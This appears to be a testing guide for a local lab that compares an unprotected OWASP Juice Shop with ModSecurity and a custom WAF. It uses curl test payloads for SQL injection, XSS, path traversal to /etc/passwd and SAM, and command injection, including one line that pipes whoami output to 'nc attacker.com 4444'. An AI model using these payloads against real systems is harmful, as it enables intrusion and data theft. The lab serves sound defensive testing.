# Testing Guide

## Quick Start

### 1. Verify Labs Running

```bash
docker compose ps
```

All services should show "Up" status.

## Manual Testing

### Test 1: Unprotected Application

Access OWASP Juice Shop directly:
```
http://localhost:3000
```

Try an attack:
```bash
curl "http://localhost:3000/rest/products?_expand=reviews" \
  -d "search=' OR '1'='1"
```

**Expected**: Vulnerable response or SQL results

### Test 2: Protected by ModSecurity

Same attack through WAF:
```bash
curl "http://localhost:8081/rest/products?_expand=reviews" \
  -d "search=' OR '1'='1"
```

**Expected**: 403 Forbidden (blocked)

### Test 3: Protected by Custom WAF

Same attack through custom WAF:
```bash
curl "http://localhost:8082/rest/products?_expand=reviews" \
  -d "search=' OR '1'='1"
```

**Expected**: 403 Forbidden with custom block page

## Automated Testing

### Run Comprehensive Attack Script

```bash
cd testing
python attack_script.py
```

This tests all three targets against:
- 10 SQL injection payloads
- 10 XSS payloads
- 5 path traversal payloads
- 6 command injection payloads
- 5 normal queries (baseline)

Results are saved to `testing/results/`:
- `results_YYYYMMDD_HHMMSS.json` - Full results
- `results_YYYYMMDD_HHMMSS.csv` - Summary table
- `results_YYYYMMDD_HHMMSS.md` - Markdown report

### Expected Results

```
Target              Total Payloads   Blocked   Allowed   Block Rate
Unprotected App     40               0         40        0%
ModSecurity WAF     40               28-32     8-12      70-80%
Custom WAF          40               24-30     10-16     60-75%
```

## Manual Attack Scenarios

### SQL Injection Tests

```bash
# Test 1: UNION SELECT
curl "http://localhost:8082?id=1 UNION SELECT * FROM users"

# Test 2: OR condition
curl "http://localhost:8082?login=' OR '1'='1"

# Test 3: DROP TABLE
curl "http://localhost:8082?id=1; DROP TABLE users;--"

# Test 4: Time-based
curl "http://localhost:8082?id=1' AND SLEEP(5)--"
```

### XSS Tests

```bash
# Test 1: Script tag
curl "http://localhost:8082?msg=<script>alert(1)</script>"

# Test 2: Event handler
curl "http://localhost:8082?img=<img src=x onerror=alert(1)>"

# Test 3: JavaScript protocol
curl "http://localhost:8082?link=javascript:alert(1)"

# Test 4: SVG
curl "http://localhost:8082?svg=<svg onload=alert(1)>"
```

### Path Traversal Tests

```bash
# Unix files
curl "http://localhost:8082?file=../../../etc/passwd"

# Windows files
curl "http://localhost:8082?file=..\\..\\..\\windows\\system32\\config\\sam"

# Encoded
curl "http://localhost:8082?file=%2e%2e%2fetc%2fpasswd"
```

### Command Injection Tests

```bash
# Test 1: Semicolon
curl "http://localhost:8082?cmd=ls; cat /etc/passwd"

# Test 2: Pipe
curl "http://localhost:8082?cmd=whoami | nc attacker.com 4444"

# Test 3: AND operator
curl "http://localhost:8082?cmd=ping&& whoami"
```

## Reading Logs

### Custom WAF Logs

```bash
# View recent blocked requests
docker exec custom-waf tail -f /app/logs/blocked_requests.jsonl

# Pretty print JSON logs
docker exec custom-waf cat /app/logs/blocked_requests.jsonl | python -m json.tool

# Count blocked requests
docker exec custom-waf wc -l /app/logs/blocked_requests.jsonl
```

### ModSecurity Logs

```bash
# View ModSecurity audit log
docker exec modsecurity-waf tail -f /var/log/modsecurity/modsec_audit.log

# View nginx error log
docker exec modsecurity-waf tail -f /var/log/nginx/error.log

# View nginx access log
docker exec modsecurity-waf tail -f /var/log/nginx/access.log
```

## Metrics Endpoints

### Custom WAF Metrics

```bash
# Health check
curl http://localhost:8082/waf/health

# Statistics
curl http://localhost:8082/waf/metrics

# Configuration
curl http://localhost:8082/waf/config
```

Example metrics output:
```json
{
  "total_requests": 150,
  "allowed_requests": 130,
  "blocked_requests": 20,
  "block_rate": 13.33,
  "top_triggered_rules": {
    "SQLI-001": 8,
    "XSS-001": 7,
    "CMD-001": 5
  },
  "rules_info": {
    "total": 26,
    "enabled": 26
  }
}
```

## Performance Testing

### Measure Latency

```bash
# Normal request
time curl http://localhost:3000

# Through ModSecurity
time curl http://localhost:8081

# Through Custom WAF
time curl http://localhost:8082
```

### Stress Testing

```bash
# Install ab (Apache Bench)
# macOS: brew install httpd
# Ubuntu: apt-get install apache2-utils

# Test unprotected (baseline)
ab -n 1000 -c 10 http://localhost:3000/

# Test ModSecurity
ab -n 1000 -c 10 http://localhost:8081/

# Test Custom WAF
ab -n 1000 -c 10 http://localhost:8082/
```

## OWASP ZAP Baseline Scan

Run professional vulnerability scan:

```bash
cd testing/zap
bash baseline-scan.sh
```

Or manually:

```bash
# Against unprotected
docker run -v $(pwd):/zap/wrk:rw --rm -t owasp/zap2docker-baseline \
  zap-baseline.py -t http://localhost:3000 -r report_unprotected.html

# Against ModSecurity
docker run -v $(pwd):/zap/wrk:rw --rm -t owasp/zap2docker-baseline \
  zap-baseline.py -t http://localhost:8081 -r report_modsecurity.html

# Against Custom WAF
docker run -v $(pwd):/zap/wrk:rw --rm -t owasp/zap2docker-baseline \
  zap-baseline.py -t http://localhost:8082 -r report_custom_waf.html
```

## Troubleshooting

### Request Bypasses WAF

1. Check if rule is enabled: `/waf/config`
2. Check rule patterns in `rules/rules.yaml`
3. Verify normalization is working
4. Test with `-v` flag for verbose output

### False Positives

1. Lower anomaly threshold
2. Disable specific rule for path
3. Check allowlist in rules.yaml

### High Latency

1. Check rule count (too many rules?)
2. Verify network connectivity
3. Check container resources
4. Monitor CPU/Memory usage

## Next Steps

- Read [Tuning Guide](tuning-guide.md) for customization
- Check [Final Report](../report/final-report.md) for analysis
- Review [Comparison Document](comparison-fortiweb-modsecurity-custom.md)
